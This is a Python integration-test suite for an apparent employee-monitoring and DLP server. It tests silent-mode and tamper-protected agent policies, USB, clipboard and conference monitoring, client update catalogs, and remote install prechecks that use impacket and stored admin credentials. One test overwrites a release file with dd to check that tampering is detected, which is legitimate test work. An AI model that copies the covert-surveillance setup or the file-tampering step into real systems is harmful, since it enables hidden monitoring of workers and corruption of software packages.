    for bad in ("timestamp,turnstile,card\n", "not-a-date,КПП-1,CARD-1001\n", "2026-12-19T08:00:00Z,КПП-1\n",
                "2026-12-19T08:00:00Z,\"КПП-1,CARD-1001\n"):
        call("POST", "/skud/import", actor="admin", status=400, data={"content": bad})
    content = ("timestamp,turnstile,card\n"
               "2026-12-19T08:00:00Z,\"КПП-1, вход\",CARD-1001\n"
               "2026-12-19T08:05:00+03:00,КПП-2,UNKNOWN-9\n"
               "2026-12-19T08:00:00Z,\"КПП-1, вход\",CARD-1001\n")
    imported = call("POST", "/skud/import", actor="admin", data={"content": content})
    expect(imported == {"rows": 3, "imported": 2, "duplicates": 1, "matched": 1},
           f"skud CSV imported with duplicate and match: {imported}")
    listed = call("GET", "/skud/events", actor="analyst")
    expect(listed["total"] == 2 and listed["matched"] == 1 and len(listed["items"]) == 2,
           "skud events list shows totals")
    matched = next(item for item in listed["items"] if item["card"] == "CARD-1001")
    expect(matched["accountName"] == "skud-user" and matched["turnstile"] == "КПП-1, вход" and
           matched["occurredAt"].startswith("2026-12-19T08:00:00"), "skud CSV quoted field and user mapping")
    unknown = next(item for item in listed["items"] if item["card"] == "UNKNOWN-9")
    expect(unknown["accountName"] == "" and unknown["occurredAt"].startswith("2026-12-19T05:05:00"),
           "skud unknown card kept and timestamp converted to UTC")
    search = call("GET", "/skud/events?q=" + urllib.parse.quote("КПП-2"), actor="analyst")
    expect(search["total"] == 1 and search["items"][0]["card"] == "UNKNOWN-9", "skud search by turnstile")
    by_user = call("GET", "/skud/events?q=skud-user", actor="analyst")
    expect(by_user["total"] == 1 and by_user["items"][0]["card"] == "CARD-1001", "skud search by account")
    call("GET", "/skud/events?limit=0", actor="analyst", status=400)
    audit = call("GET", "/audit?action=import_skud_csv&limit=2", actor="owner")
    expect(len(audit) >= 1 and audit[0]["target"] == "3:2:1", "skud import is audited")


def verify_stealth_policy(call, enrollment):
    call("POST", "/policies", actor="analyst", status=403, data={"enabled": True, "categories": ["clipboard"],
         "applications": [], "description": "Forbidden", "silentModeEnabled": True})
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": "stealth-live", "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="stealth-client"))
    policy = call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["clipboard"],
        applications=["*"], group="stealth-live", description="Synthetic silent tamper policy",
        silentModeEnabled=True, tamperProtectionEnabled=True))
    expect(policy["silentModeEnabled"] is True and policy["tamperProtectionEnabled"] is True,
           "silent mode and tamper protection flags are stored in policy")
    delivered = call("GET", "/device/policy", key=device["deviceToken"])
    expect(delivered["silentModeEnabled"] is True and delivered["tamperProtectionEnabled"] is True,
           "silent mode and tamper protection flags are delivered to the Windows agent")
    default_policy = call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["clipboard"],
        applications=["*"], group="stealth-default", description="Synthetic default policy"))
    expect(default_policy["silentModeEnabled"] is False and default_policy["tamperProtectionEnabled"] is False,
           "silent mode and tamper protection default to off")
    default_device = call("POST", "/enroll", data=dict(enrollment,
        token=call("POST", "/enrollment-tokens", actor="admin", data={"group": "stealth-default", "minutes": 5})["token"],
        hostname="stealth-default-client"))
    default_delivered = call("GET", "/device/policy", key=default_device["deviceToken"])
    expect(default_delivered["silentModeEnabled"] is False and default_delivered["tamperProtectionEnabled"] is False,
           "default policy disables silent mode and tamper protection")


def verify_watermark_conference(call, enrollment):
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": "media-overlay", "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="overlay-client"))
    base = dict(enabled=True, categories=["watermark", "conference"], applications=["teams.exe", "notepad.exe"],
                group="media-overlay", description="Synthetic watermark and VKS policy")
    for field, value in (("watermarkOpacity", 300), ("watermarkFontSize", 5), ("watermarkAngle", 91),
                         ("watermarkRefreshSeconds", 30), ("conferenceApplications", [".exe"]),
                         ("conferenceApplications", [])):
        call("POST", "/policies", actor="admin", status=400, data=dict(base, **{field: value}))
    policy = call("POST", "/policies", actor="admin", data=dict(base, watermarkOpacity=120, watermarkFontSize=32,
        watermarkAngle=45, watermarkRefreshSeconds=120, conferenceApplications=["teams.exe"]))
    expect(policy["watermarkOpacity"] == 120 and policy["watermarkFontSize"] == 32 and
           policy["watermarkAngle"] == 45 and policy["watermarkRefreshSeconds"] == 120 and
           policy["conferenceApplications"] == ["teams.exe"], "watermark and conference settings stored in policy")
    delivered = call("GET", "/device/policy", key=device["deviceToken"])
    expect(delivered["watermarkOpacity"] == 120 and delivered["conferenceApplications"] == ["teams.exe"],
           "watermark and conference settings delivered to Windows agent")
    now = dt.datetime.now(dt.timezone.utc)
    common = dict(occurredAt=now.isoformat(), category="conference", source="windows-conference",
                  account="S-1-5-21-1-2-3-1000", session="2", result="observed")
    started = dict(common, id=str(uuid.uuid4()), action="conference-started", context={"application": "teams.exe"})
    wrong = dict(common, id=str(uuid.uuid4()), action="conference-started", context={"application": "zoom.exe"})
    ended = dict(common, id=str(uuid.uuid4()), action="conference-ended",
                 context={"application": "teams.exe", "durationMs": "5000"})
    bad_duration = dict(common, id=str(uuid.uuid4()), action="conference-ended",
                        context={"application": "teams.exe", "durationMs": "0"})
    extra = dict(common, id=str(uuid.uuid4()), action="conference-started",
                 context={"application": "teams.exe", "extra": "drop"})
    result = call("POST", "/device/events", key=device["deviceToken"],
                  data={"events": [started, wrong, ended, bad_duration, extra]})
    expect(result == {"accepted": 3, "discarded": 2, "duplicates": 0},
           f"conference events validated by policy applications: {result}")
    events = call("GET", params("/events", deviceId=device["deviceId"]), actor="owner")
    by_id = {row["id"]: row for row in events}
    expect(by_id[started["id"]]["actionLabel"].startswith("Начало участия в ВКС") and
           by_id[ended["id"]]["actionLabel"].startswith("Завершение участия в ВКС"),
           "conference action labels are rendered")


def verify_usb_mass_copy(call, enrollment):
    base = dict(enabled=True, categories=["usb"], applications=["*"], group="mass-live",
                description="Synthetic USB mass copy policy")
    for field, value in (("usbMassCopyFiles", 1), ("usbMassCopyFiles", 1001),
                         ("usbMassCopyWindowSeconds", 9), ("usbMassCopyWindowSeconds", 3601)):
        call("POST", "/policies", actor="admin", status=400, data=dict(base, usbMassCopyEnabled=True, **{field: value}))
    call("POST", "/policies", actor="admin", status=400,
         data=dict(base, categories=["clipboard"], usbMassCopyEnabled=True))
    policy = call("POST", "/policies", actor="admin", data=dict(base, usbMassCopyEnabled=True,
        usbMassCopyFiles=5, usbMassCopyWindowSeconds=60))
    expect(policy["usbMassCopyEnabled"] is True and policy["usbMassCopyFiles"] == 5 and
           policy["usbMassCopyWindowSeconds"] == 60, "USB mass copy policy fields stored")
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": "mass-live", "minutes": 5})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="mass-copy-client"))
    delivered = call("GET", "/device/policy", key=device["deviceToken"])
    expect(delivered["usbMassCopyEnabled"] is True and delivered["usbMassCopyFiles"] == 5,
           "USB mass copy policy delivered")
    now = dt.datetime.now(dt.timezone.utc)
    def mass_event(count="5", window="60"):
        return dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="usb", source="windows-usb-control",
                    account="S-1-5-21-1-2-3-1000", session="2", action="usb-mass-copy", result="observed",
                    context={"deviceClass": "flash", "deviceInstanceId": "USBSTOR\\DISK\\SYNTHETIC",
                             "volumeSerial": "1234ABCD", "usbPolicyMode": "monitor", "usbDecision": "monitored",
                             "fileCount": count, "windowSeconds": window})
    good = mass_event()
    low = mass_event("4")
    bad_window = mass_event("6", "5")
    result = call("POST", "/device/events", key=device["deviceToken"], data={"events": [good, low, bad_window]})
    expect(result == {"accepted": 1, "discarded": 2, "duplicates": 0},
           f"USB mass copy event validation: {result}")
    events = call("GET", params("/events", deviceId=device["deviceId"]), actor="owner")
    expect(any(row["id"] == good["id"] and "Массовое копирование" in row["actionLabel"] for row in events),
           "USB mass copy event is accepted and labelled")


def verify_catalog(call):
    call("GET", "/catalog", status=401)
    data = call("GET", "/catalog", actor="analyst")
    categories = {row["key"] for row in data["categories"]}
    expect(data["schema"] == 52 and data["version"] and {"conference", "watermark", "usb", "clipboard"} <= categories and
           {"conference-started", "conference-ended", "usb-mass-copy", "udp-endpoint-observed"} <= set(data["actions"]) and
           data["notificationKinds"] == ["incident", "device", "integration", "system"] and
           data["roles"] == ["owner", "admin", "analyst"] and
           data["licensing"]["perUserLicensing"] is False and
           data["catalogs"]["usbDeviceClasses"] == ["flash", "external-disk", "cd-dvd", "mtp", "unknown"] and
           data["workCalendar"]["mode"] == "timezone", f"catalog dictionaries: {data}")
    owner = call("GET", "/catalog", actor="owner")
    expect(owner["schema"] == 52 and any(row["label"] == "ВКС-контроль" for row in owner["categories"]),
           "catalog available to owner with Russian category labels")
    html = call("GET", "/readonly/", binary=True).decode()
    expect('src="/readonly.js"' in html and 'href="/readonly.css"' in html and "<script>" not in html and
           "<style" not in html and " on" not in html, "readonly page uses external CSP-compatible assets")
    expect(len(call("GET", "/readonly.js", binary=True)) > 100 and
           b"font-family" in call("GET", "/readonly.css", binary=True),
           "readonly static assets are served")


def verify_client_releases(call, config, directory):
    old_version, latest_version, future_version = "0.38.0", "0.39.0", "0.40.0"
    old_exe = b"old-windows-installer-fixture"
    latest_exe = b"latest-windows-installer-fixture"
    latest_msi = b"latest-windows-msi-fixture"
    future_exe = b"future-windows-installer-fixture"
    linux_tar = b"latest-linux-agent-tar-gz-fixture"
    linux_signature = base64.b64encode(bytes(range(64))).decode()

    def digest(content):
        return hashlib.sha256(content).hexdigest()

    old_entry = {
        "version": old_version,
        "name": f"DLPsimple-Setup-v{old_version}-win-x64.exe",
        "sha256": digest(old_exe),
        "size": len(old_exe),
        "releasedAt": "2030-01-01T00:00:00Z",
        "notes": "old fixture",
        "compatibleServer": "0.1.0",
    }
    latest_entry = {
        "version": latest_version,
        "name": f"DLPsimple-Setup-v{latest_version}-win-x64.exe",
        "sha256": digest(latest_exe),
        "size": len(latest_exe),
        "releasedAt": "2020-01-01T00:00:00Z",
        "notes": "latest fixture",
        "compatibleServer": "0.1.0",
        "msiName": f"DLPsimple-Agent-v{latest_version}-win-x64.msi",
        "msiSha256": digest(latest_msi),
        "msiSize": len(latest_msi),
        "linuxName": f"DLPsimple-Agent-v{latest_version}-linux-x64.tar.gz",
        "linuxSha256": digest(linux_tar),
        "linuxSize": len(linux_tar),
        "linuxSignature": linux_signature,
    }
    future_entry = {
        "version": future_version,
        "name": f"DLPsimple-Setup-v{future_version}-win-x64.exe",
        "sha256": digest(future_exe),
        "size": len(future_exe),
        "releasedAt": "2031-01-01T00:00:00Z",
        "notes": "incompatible fixture",
        "compatibleServer": "99.0.0",
    }
    catalog_entries = [
        (old_entry, {old_entry["name"]: old_exe}),
        (latest_entry, {latest_entry["name"]: latest_exe,
                        latest_entry["linuxName"]: linux_tar, latest_entry["msiName"]: latest_msi}),
        (future_entry, {future_entry["name"]: future_exe}),
    ]
    install_release_catalog(config, directory, catalog_entries)

    releases = call("GET", "/client-releases", actor="admin")
    expect(len(releases) == 1 and releases[0]["version"] == latest_version and
           releases[0]["name"] == latest_entry["name"] and
           releases[0]["msiName"] == latest_entry["msiName"] and
           releases[0]["msiSha256"] == latest_entry["msiSha256"] and
           releases[0]["msiSize"] == latest_entry["msiSize"] and
           releases[0]["linuxName"] == latest_entry["linuxName"] and
           releases[0]["linuxSha256"] == latest_entry["linuxSha256"] and
           releases[0]["linuxSize"] == latest_entry["linuxSize"] and
           releases[0]["linuxSignature"] == linux_signature and
           releases[0]["downloadUrl"] == "/api/v1/client-releases/" + latest_entry["name"] and
           releases[0]["linuxDownloadUrl"] == "/api/v1/client-releases/" + latest_entry["linuxName"] and
           releases[0]["msiDownloadUrl"] == "/api/v1/client-releases/" + latest_entry["msiName"],
           f"client release catalog exposes only the latest compatible entry: {releases}")
    expect(call("GET", releases[0]["downloadUrl"].removeprefix("/api/v1"), actor="admin", binary=True) == latest_exe,
           "latest Windows release download")
    expect(call("GET", releases[0]["linuxDownloadUrl"].removeprefix("/api/v1"), actor="admin", binary=True) == linux_tar,
           "latest Linux release download")
    call("GET", "/client-releases/" + old_entry["name"], actor="admin", status=404)
    call("GET", "/client-releases/" + future_entry["name"], actor="admin", status=404)

    bundle = call("POST", "/client-releases/kit", actor="admin", binary=True, data={})
    with zipfile.ZipFile(io.BytesIO(bundle)) as kit:
        expect(latest_entry["name"] in kit.namelist() and old_entry["name"] not in kit.namelist() and
               kit.read(latest_entry["name"]) == latest_exe,
               "client kit without a package selects the newest version, not the newest releasedAt")
    call("POST", "/client-releases/kit", actor="admin", status=409, data={"package": old_entry["name"]})
    call("POST", "/client-releases/kit", actor="admin", status=409, data={"package": future_entry["name"]})
    call("POST", "/operations", actor="admin", status=409, data=dict(
        operation="install_windows", releaseId=old_entry["name"], targets=["PC-01"],
        username="DOMAIN\\user", password="Synthetic install password", group="", tokenMinutes=90))

    group = "latest-agent-fixture"
    policy = call("POST", "/policies", actor="owner", data=dict(
        enabled=True,
        categories=["application", "software-inventory", "hardware-inventory", "ai", "screen", "file"],
        applications=["synthetic.exe"], description="Latest agent version fixture", group=group,
        fileShadowCopyEnabled=True, shadowMaxBytes=2048,
        aiControl={"clients": ["chatgpt.exe"], "detectSecrets": False, "captureOnFocus": False}))

    def enroll(hostname, platform=None, version="0.1.0"):
        token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
        payload = dict(token=token, hostname=hostname, os="Test OS", version=version)
        if platform:
            payload["platform"] = platform
        return call("POST", "/enroll", data=payload)

    windows = enroll("latest-windows", version="0.1.0")
    linux = enroll("latest-linux", platform="linux", version="0.1.0")
    macos = enroll("latest-macos", platform="macos", version=latest_version)
    corporate = call("POST", "/sources", actor="owner", data={"name": "Latest corporate source", "kind": "corporate"})
    windows_plan_url = "/api/v1/device/update/package"
    windows_msi_plan_url = f"/api/v1/device/update/package?version={latest_version}&format=msi"
    linux_plan_url = f"/api/v1/device/update/package?version={latest_version}"

    plan = call("GET", "/device/update", key=windows["deviceToken"])
    expected_windows_plan = {
        "version": latest_version, "sha256": digest(latest_exe), "size": len(latest_exe),
        "downloadUrl": windows_plan_url,
        "msiDownloadUrl": windows_msi_plan_url,
        "msiSha256": digest(latest_msi), "msiSize": len(latest_msi),
    }
    expect(plan == expected_windows_plan, f"Windows update plan: {plan}")
    expect(plan["downloadUrl"] == "/api/v1/device/update/package" and "?" not in plan["downloadUrl"],
           "Windows update plan keeps the legacy plain downloadUrl contract")
    expect(call("GET", plan["downloadUrl"].removeprefix("/api/v1"), key=windows["deviceToken"], binary=True) == latest_exe,
           "Windows update package matches the plan")
    expect(call("GET", plan["msiDownloadUrl"].removeprefix("/api/v1"), key=windows["deviceToken"],
                binary=True) == latest_msi,
           "Windows MSI package matches the plan")
    expect(call("GET", f"/device/update/package?version={latest_version}", key=windows["deviceToken"],
                binary=True) == latest_exe,
           "Windows update package with the current version returns the same package")
    expect(call("GET", f"/device/update/package?version={latest_version}&format=exe", key=windows["deviceToken"],
                binary=True) == latest_exe, "explicit EXE format returns the EXE package")
    expect(call("GET", "/device/update/package", key=windows["deviceToken"], binary=True) == latest_exe,
           "legacy package request without version still serves the latest Windows package")
    call("GET", "/device/update/package?format=bogus", key=windows["deviceToken"], status=400)
    call("GET", "/device/update/package?format=msi", key=linux["deviceToken"], status=400)
    call("GET", "/device/update/package?version=" + old_version, key=windows["deviceToken"], status=409)
    call("GET", f"/device/update/package?version={old_version}&format=msi", key=windows["deviceToken"], status=409)
    audit = call("GET", "/audit?action=download_client_update&limit=8", actor="owner")
    expect(any(row["target"] == latest_version for row in audit), "client update download is audited")

    linux_plan = call("GET", "/device/update", key=linux["deviceToken"])
    expect(linux_plan == {"version": latest_version, "sha256": digest(linux_tar), "size": len(linux_tar),
                          "downloadUrl": linux_plan_url, "signature": linux_signature},
           f"Linux update plan: {linux_plan}")
    expect(call("GET", linux_plan["downloadUrl"].removeprefix("/api/v1"), key=linux["deviceToken"], binary=True) == linux_tar,
           "Linux update package serves the signed tarball")
    expect(call("GET", "/device/update/package", key=linux["deviceToken"], binary=True) == linux_tar,
           "Linux package request without version still serves the latest Linux package")
    call("GET", "/device/update/package?version=" + old_version, key=linux["deviceToken"], status=409)
    expect(call("GET", "/device/update/package", key=windows["deviceToken"], binary=True) == latest_exe,
           "Windows agent never receives the Linux package")
    for key in (macos["deviceToken"], corporate["deviceToken"]):
        call("GET", "/device/update", key=key, status=403)
        call("GET", "/device/update/package", key=key, status=403)

    now = dt.datetime.now(dt.timezone.utc)
    sid = "S-1-5-21-1-2-3-5001"

    def app_event():
        return dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="application",
                    source="windows-session", account=sid, session="1", action="foreground-entered",
                    result="observed", context={"application": "synthetic.exe"})

    call("POST", "/device/heartbeat", key=windows["deviceToken"], status=204,
         data=dict(version="0.1.0", policyVersion=policy["version"], queueDepth=0, error="", sourceStatus={}))
    call("POST", "/device/events", key=windows["deviceToken"], data={"events": [app_event()]}, status=426)
    jpeg = (pathlib.Path(__file__).with_name("fixtures") / "tiny.jpg").read_bytes()
    call("POST", "/device/screenshots/" + str(uuid.uuid4()), key=windows["deviceToken"], status=426,
         headers={"Content-Type": "image/jpeg", "X-DLP-Account": sid}, raw=jpeg)
    shadow_query = urllib.parse.urlencode({"eventId": str(uuid.uuid4()), "category": "file",
                                           "filename": "example.txt", "mediaType": "text/plain",
                                           "truncated": "false"})
    call("POST", f"/device/shadow-copies/{uuid.uuid4()}?{shadow_query}", key=windows["deviceToken"], status=426,
         headers={"Content-Type": "application/octet-stream"}, raw=b"x")
    call("POST", f"/device/recordings/{uuid.uuid4()}?eventId={uuid.uuid4()}", key=windows["deviceToken"],
         status=426, headers={"Content-Type": "application/octet-stream"}, raw=b"x")
    software = dict(snapshotId=str(uuid.uuid4()), collectedAt=now.isoformat(),
                    items=[dict(name="Synthetic App", publisher="Test", version="1.0")])
    hardware = dict(snapshotId=str(uuid.uuid4()), collectedAt=now.isoformat(), architecture="x64",
                    logicalCpuCount=4, memoryBytes=8 * 1024**3)
    ai_snapshot = dict(snapshotId=str(uuid.uuid4()), collectedAt=now.isoformat(),
                       items=[dict(kind="desktop", name="Synthetic AI", version="1.0")])
    call("POST", "/device/software-inventory", key=windows["deviceToken"], data=software, status=426)
    call("POST", "/device/hardware-inventory", key=windows["deviceToken"], data=hardware, status=426)
    call("POST", "/device/ai-inventory", key=windows["deviceToken"], data=ai_snapshot, status=426)

    call("POST", "/device/heartbeat", key=windows["deviceToken"], status=204,
         data=dict(version=latest_version, policyVersion=policy["version"], queueDepth=0, error="", sourceStatus={}))
    accepted = call("POST", "/device/events", key=windows["deviceToken"], data={"events": [app_event()]})
    expect(accepted == {"accepted": 1, "discarded": 0, "duplicates": 0},
           f"latest Windows agent event accepted: {accepted}")
    good = app_event()
    bad = dict(good, id=str(uuid.uuid4()), category="invalid-category")
    result = call("POST", "/device/events", key=windows["deviceToken"], data={"events": [bad, good]})
    expect(result == {"accepted": 1, "discarded": 1, "duplicates": 0},
           f"invalid event element is discarded without rejecting the batch: {result}")

    linux_event = dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="application",
                       source="linux-window", account="alice", session="1", action="foreground-observed",
                       result="observed", context={"application": "synthetic.exe", "wmClass": "Synthetic"})
    call("POST", "/device/events", key=linux["deviceToken"], data={"events": [linux_event]}, status=426)
    call("POST", "/device/heartbeat", key=linux["deviceToken"], status=204,
         data=dict(version=latest_version, policyVersion=policy["version"], queueDepth=0, error="", sourceStatus={}))
    expect(call("POST", "/device/events", key=linux["deviceToken"],
                data={"events": [linux_event]})["accepted"] == 1,
           "latest Linux agent event accepted after heartbeat")
    verify_asset_groups_precheck_and_bundle(call, config, directory, latest_entry, latest_version, latest_msi,
                                            old_entry)

    no_msi_entry = {key: value for key, value in latest_entry.items()
                    if key not in ("msiName", "msiSha256", "msiSize")}
    try:
        install_release_catalog(config, directory, [
            (old_entry, {old_entry["name"]: old_exe}),
            (no_msi_entry, {no_msi_entry["name"]: latest_exe, no_msi_entry["linuxName"]: linux_tar}),
        ])
        plan_without_msi = call("GET", "/device/update", key=windows["deviceToken"])
        expect(plan_without_msi == {"version": latest_version, "sha256": digest(latest_exe),
                                    "size": len(latest_exe), "downloadUrl": windows_plan_url},
               f"Windows update plan omits MSI fields when catalog has no MSI: {plan_without_msi}")
        call("GET", "/device/update/package?format=msi", key=windows["deviceToken"], status=404)
        expect(call("GET", "/device/update/package", key=windows["deviceToken"], binary=True) == latest_exe,
               "Windows EXE package still works without MSI in catalog")
        call("GET", "/client-releases/ad-bundle", actor="admin", status=409)
    finally:
        install_release_catalog(config, directory, catalog_entries)

    try:
        container = release_container(config)
        tampered = (f"printf 'X' | dd of=/var/lib/dlpsimple/releases/{latest_entry['msiName']} "
                    "bs=1 seek=0 conv=notrunc 2>/dev/null")
        subprocess.run(["docker", "exec", "--user", "0", container, "sh", "-euc", tampered], check=True)
        call("GET", "/device/update/package?format=msi", key=windows["deviceToken"], status=409)
        call("GET", "/client-releases/ad-bundle", actor="admin", status=409)
    finally:
        install_release_catalog(config, directory, catalog_entries)


def verify_asset_groups_precheck_and_bundle(call, config, directory, latest_entry, latest_version, latest_msi,
                                            old_entry):
    mask_group = "Mask Lab"
    masks = {}
    for hostname in ("WS-MASK-01", "WS-MASK-1", "WS-MASK-10"):
        token = call("POST", "/enrollment-tokens", actor="admin",
                     data={"minutes": 5, "group": mask_group})["token"]
        masks[hostname] = call("POST", "/enroll", data=dict(token=token, hostname=hostname,
                                                            os="Windows test", version="0.1.0"))

    def mask_names(**values):
        page = call("GET", params("/fleet/devices", group=mask_group, **values), actor="admin")
        return {item["hostname"] for item in page["items"]}, page["total"]

    names, _ = mask_names(q="WS-MASK-0?")
    expect(names == {"WS-MASK-01"}, f"? matches one character: {names}")
    names, _ = mask_names(q="ws-mask-0?")
    expect(names == {"WS-MASK-01"}, f"mask matching is case-insensitive: {names}")
    names, _ = mask_names(q="WS-MASK-*")
    expect(names == set(masks), f"* matches any suffix: {names}")
    names, _ = mask_names(q="WS-MASK-?0")
    expect(names == {"WS-MASK-10"}, f"? works at a fixed position: {names}")
    names, _ = mask_names(q="MASK-01")
    expect(names == {"WS-MASK-01"}, f"plain substring search is preserved: {names}")
    _, total = mask_names(q="*%*")
    expect(total == 0, "percent in a mask is literal, not an SQL wildcard")
    _, total = mask_names(q="WS-MASK-0_")
    expect(total == 0, "underscore in a mask is literal, not an SQL wildcard")

    call("PATCH", "/fleet/devices/group", actor="admin", status=409,
         data={"ids": [str(uuid.uuid4()) for _ in range(101)], "group": "Bulk Rollback Group"})
    call("PATCH", "/fleet/devices/group", actor="admin", status=400,
         data={"ids": [str(uuid.uuid4()) for _ in range(501)], "group": "Too Many Group"})
    call("PATCH", "/fleet/devices/group", actor="admin", status=400,
         data={"ids": [], "group": "Empty Bulk"})
    groups = {row["name"]: row["parent"] for row in call("GET", "/fleet/groups", actor="admin")}
    expect("Bulk Rollback Group" not in groups, "failed bulk assignment rolls back group creation")
    bulk_group = "New Group Via Bulk"
    mask_ids = [masks[name]["deviceId"] for name in masks]
    result = call("PATCH", "/fleet/devices/group", actor="admin",
                  data={"ids": mask_ids, "group": bulk_group})
    expect(result == {"updated": 3}, f"bulk assignment response: {result}")
    groups = {row["name"]: row["parent"] for row in call("GET", "/fleet/groups", actor="admin")}
    expect(bulk_group in groups and groups[bulk_group] is None,
           "bulk assignment registers the new fleet group")
    assigned = call("GET", params("/fleet/devices", group=bulk_group), actor="admin")
    expect({item["id"] for item in assigned["items"]} == set(mask_ids) and
           all(item["group"] == bulk_group for item in assigned["items"]),
           "all bulk stations move to the new group")
    call("PATCH", "/fleet/devices/group", actor="admin", status=409,
         data={"ids": mask_ids + [str(uuid.uuid4())], "group": "No Partial Move"})

    platform_group = "Precheck Platform"
    token = call("POST", "/enrollment-tokens", actor="admin",
                 data={"minutes": 5, "group": platform_group})["token"]
    linux_device = call("POST", "/enroll", data=dict(token=token, hostname="PRECHECK-LINUX-01",
                                                      platform="linux", os="Ubuntu 24.04", version="0.1.0"))
    token = call("POST", "/enrollment-tokens", actor="admin",
                 data={"minutes": 5, "group": platform_group})["token"]
    legacy_device = call("POST", "/enroll", data=dict(token=token, hostname="PRECHECK-OLD-01",
                                                      os="Windows 7 Professional", version="0.1.0"))
    call("POST", "/device/heartbeat", key=masks["WS-MASK-01"]["deviceToken"], status=204,
         data=dict(version=latest_version, policyVersion=0, queueDepth=0, error="", sourceStatus={}))
    call("POST", "/device/heartbeat", key=legacy_device["deviceToken"], status=204,
         data=dict(version="0.1.0", policyVersion=0, queueDepth=0, error="", sourceStatus={}))
    call("POST", "/device/heartbeat", key=linux_device["deviceToken"], status=204,
         data=dict(version="0.1.0", policyVersion=0, queueDepth=0, error="", sourceStatus={}))

    precheck = "/operations/install-precheck"
    account = "/operations/install-account"
    container = release_container(config)
    info = json.loads(subprocess.run(["docker", "inspect", container], capture_output=True, text=True,
                                     check=True).stdout)[0]
    mounts = {mount["Destination"]: mount["Name"] for mount in info["Mounts"] if mount.get("Name")}
    reports_volume = mounts["/var/lib/dlpsimple/operations/reports"]
    requests_volume = mounts["/var/lib/dlpsimple/operations/requests"]

    def host_files(command):
        subprocess.run(["docker", "run", "--rm", "--network", "none", "--entrypoint", "sh",
                        "-v", f"{reports_volume}:/reports", "-v", f"{requests_volume}:/requests",
                        "postgres:17", "-euc", command], check=True)

    try:
        call("POST", precheck, actor="analyst", status=403, data={"operation": "install_windows"})
        call("POST", precheck, actor="admin", status=400, data={"operation": "update"})
        expect(call("GET", account, actor="admin")["configured"] is False, "precheck starts without saved account")
        before_ids = [item["id"] for item in call("GET", "/operations", actor="admin")["items"]]
        initial = call("POST", precheck, actor="admin", data={"operation": "install_windows"})
        expect(initial["ok"] is False and initial["workerRecent"] is False and
               initial["workerCheckedAt"] is None and initial["impacketKnown"] is False and
               initial["impacketAvailable"] is False and initial["accountConfigured"] is False and
               initial["accountUsername"] is None and initial["accountUpdatedAt"] is None and
               initial["originOk"] is True and initial["serverOrigin"] == "https://dlp.test" and
               initial["package"] == {"available": True, "version": latest_version,
                                      "releaseId": latest_entry["name"], "hasMsi": True, "isMsi": False} and
               initial["conflictActive"] is True and
               any(op["operation"] == "mount_share" and op["status"] == "queued"
                   for op in initial["activeOperations"]) and
               initial["submittedCount"] == 0 and initial["acceptedTargets"] == [] and
               initial["targetInfos"] == [],
               f"precheck without helper reports readiness: {initial}")
        codes = {issue["code"]: issue["level"] for issue in initial["issues"]}
        expect(codes.get("helper-offline") == "error" and codes.get("impacket-unknown") == "warn" and
               codes.get("account-missing") == "error" and codes.get("active-conflict") == "error" and
               codes.get("no-targets") == "error", f"precheck offline issues: {codes}")
        expect([item["id"] for item in call("GET", "/operations", actor="admin")["items"]] == before_ids,
               "precheck is read-only and never queues jobs")

        active_ids = [op["id"] for op in initial["activeOperations"]]
        for op_id in active_ids:
            uuid.UUID(op_id)
        remove = "rm -f -- " + " ".join(f"/requests/{op_id}.json /requests/{op_id}.payload"
                                        for op_id in active_ids) if active_ids else "true"
        host_files("mkdir -p /reports\n"
                   "printf '' > /reports/worker.tick\n"
                   "printf '%s' '{\"impacket\":true}' > /reports/host-capabilities.json\n"
                   "chmod 0644 /reports/worker.tick /reports/host-capabilities.json\n" + remove)
        saved = call("PUT", account, actor="admin",
                     data={"username": "TEST\\svc-admin",
                           "password": "Synthetic precheck password phrase 77"})
        expect(saved["configured"] is True and saved["username"] == "TEST\\svc-admin",
               "precheck account can be saved")
        ready = call("POST", precheck, actor="admin",
                     data={"operation": "install_windows", "releaseId": latest_entry["name"],
                           "targets": ["WS-MASK-01"]})
        expect(ready["ok"] is True and ready["workerRecent"] is True and ready["workerCheckedAt"] and
               ready["impacketKnown"] is True and ready["impacketAvailable"] is True and
               ready["accountConfigured"] is True and ready["accountUsername"] == "TEST\\svc-admin" and
               ready["accountUpdatedAt"] and ready["originOk"] is True and ready["conflictActive"] is False and
               ready["activeOperations"] == [] and ready["submittedCount"] == 1 and
               ready["acceptedTargets"] == ["WS-MASK-01"] and ready["issues"] == [],
               f"ready install precheck: {ready}")
        expect(set(ready) == {"ok", "workerRecent", "workerCheckedAt", "impacketKnown", "impacketAvailable",
                              "accountConfigured", "accountUsername", "accountUpdatedAt", "originOk",
                              "serverOrigin", "package", "conflictActive", "activeOperations", "submittedCount",
                              "acceptedTargets", "issues", "targetInfos"} and
               set(ready["package"]) == {"available", "version", "releaseId", "hasMsi", "isMsi"},
               "precheck response has the exact documented fields")
        info = ready["targetInfos"][0]
        expect(set(info) == {"target", "known", "hostname", "group", "sourceKind", "status", "version", "os",
                             "osSupported", "latestAgent", "warning"} and
               info == {"target": "WS-MASK-01", "known": True, "hostname": "WS-MASK-01", "group": bulk_group,
                        "sourceKind": "windows", "status": "online", "version": latest_version,
                        "os": "Windows test", "osSupported": True, "latestAgent": True, "warning": None},
               f"ready precheck target info: {info}")

        msi_choice = call("POST", precheck, actor="admin",
                          data={"operation": "install_windows", "releaseId": latest_entry["msiName"],
                                "targets": ["WS-MASK-01"]})
        expect(msi_choice["package"] == {"available": True, "version": latest_version,
                                         "releaseId": latest_entry["msiName"], "hasMsi": True, "isMsi": True} and
               msi_choice["ok"] is True, f"precheck resolves MSI choice: {msi_choice}")
        uninstall = call("POST", precheck, actor="admin",
                         data={"operation": "uninstall_windows", "targets": ["WS-MASK-01"]})
        expect(uninstall["package"] == {"available": True, "version": "", "releaseId": "",
                                        "hasMsi": False, "isMsi": False} and uninstall["ok"] is True,
               f"uninstall precheck does not need a package: {uninstall}")

